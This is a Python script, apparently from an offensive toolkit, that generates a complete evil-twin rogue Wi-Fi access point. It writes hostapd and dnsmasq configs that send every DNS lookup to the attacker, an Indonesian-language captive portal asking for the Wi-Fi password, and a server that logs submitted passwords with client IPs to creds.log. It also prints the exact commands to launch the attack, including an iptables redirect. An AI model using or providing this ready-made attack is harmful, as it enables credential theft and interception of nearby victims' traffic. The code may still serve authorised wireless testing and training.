#!/usr/bin/env python3
"""offensive-evil-twin - rogue AP files, generated and ready.

Writes hostapd.conf, dnsmasq.conf and a captive portal page for the SSID you
name, then prints the exact start order. Everything is a real config: point the
adapter at it and the AP comes up.
"""
import argparse
import os
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log

HOSTAPD = """interface={iface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wpa=2
wpa_passphrase={psk}
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP
"""

DNSMASQ = """interface={iface}
dhcp-range=10.0.0.10,10.0.0.100,12h
dhcp-option=3,10.0.0.1
dhcp-option=6,10.0.0.1
server=8.8.8.8
log-queries
address=/#/10.0.0.1
"""

PORTAL = """<!doctype html>
<html><head><meta name="viewport" content="width=device-width,initial-scale=1">
<title>{ssid}</title></head>
<body style="font-family:system-ui;margin:2rem">
<h2>Wi-Fi {ssid}</h2>
<p>Masukkan password Wi-Fi untuk melanjutkan.</p>
<form method="POST" action="/login">
  <input name="password" type="password" placeholder="password" required
         style="padding:.6rem;width:100%;max-width:320px">
  <button style="padding:.6rem 1rem">Connect</button>
</form>
</body></html>
"""

LOGIN = '''# portal server minimal (python3 -m http.server tidak cukup untuk POST)
import http.server, json, os
class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_GET(self):
        body = open(os.path.join(os.path.dirname(__file__), "index.html"), "rb").read()
        self.send_response(200); self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body))); self.end_headers()
        self.wfile.write(body)
    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        data = self.rfile.read(n).decode("utf-8", "ignore")
        with open(os.path.join(os.path.dirname(__file__), "creds.log"), "a") as f:
            f.write(self.client_address[0] + " " + data + "\\n")
        self.send_response(302); self.send_header("Location", "http://10.0.0.1/finish")
        self.end_headers()
http.server.HTTPServer(("0.0.0.0", 80), H).serve_forever()
'''


def run(a):
    log.banner("evil twin")
    out = a.out or "evil-twin"
    os.makedirs(out, exist_ok=True)
    files = {
        "hostapd.conf": HOSTAPD.format(iface=a.iface, ssid=a.ssid, channel=a.channel,
                                       psk=a.psk),
        "dnsmasq.conf": DNSMASQ.format(iface=a.iface),
        "index.html": PORTAL.format(ssid=a.ssid),
        "portal.py": LOGIN,
    }
    for name, src in files.items():
        path = os.path.join(out, name)
        open(path, "w").write(src)
        log.ok(f"{path}")

    log.info("urutan jalan:")
    for line in (
        f"sudo ip addr add 10.0.0.1/24 dev {a.iface}",
        f"sudo hostapd {out}/hostapd.conf",
        f"sudo dnsmasq -C {out}/dnsmasq.conf -d",
        f"sudo python3 {out}/portal.py",
        "sudo iptables -t nat -A PREROUTING -i %s -p tcp --dport 80 "
        "-j DNAT --to 10.0.0.1:80" % a.iface,
    ):
        log.raw("    " + line)

    log.warn("klien modern menolak SSID ganda tanpa PMF; evil twin paling efektif "
             "pada SSID terbuka atau saat korban memilih manual")
    log.info("kredensial portal masuk ke " + os.path.join(out, "creds.log"))
    if a.evidence:
        log.save(a.evidence, "evil-twin.txt",
                 "\n".join(f"{k}: {os.path.join(out, k)}" for k in files))
    return 0


def add_args(p):
    p.add_argument("--ssid", default="FreeWiFi")
    p.add_argument("--iface", default="wlan1")
    p.add_argument("--channel", default="6")
    p.add_argument("--psk", default="12345678")
    p.add_argument("--out", default="")
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_evil_twin", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
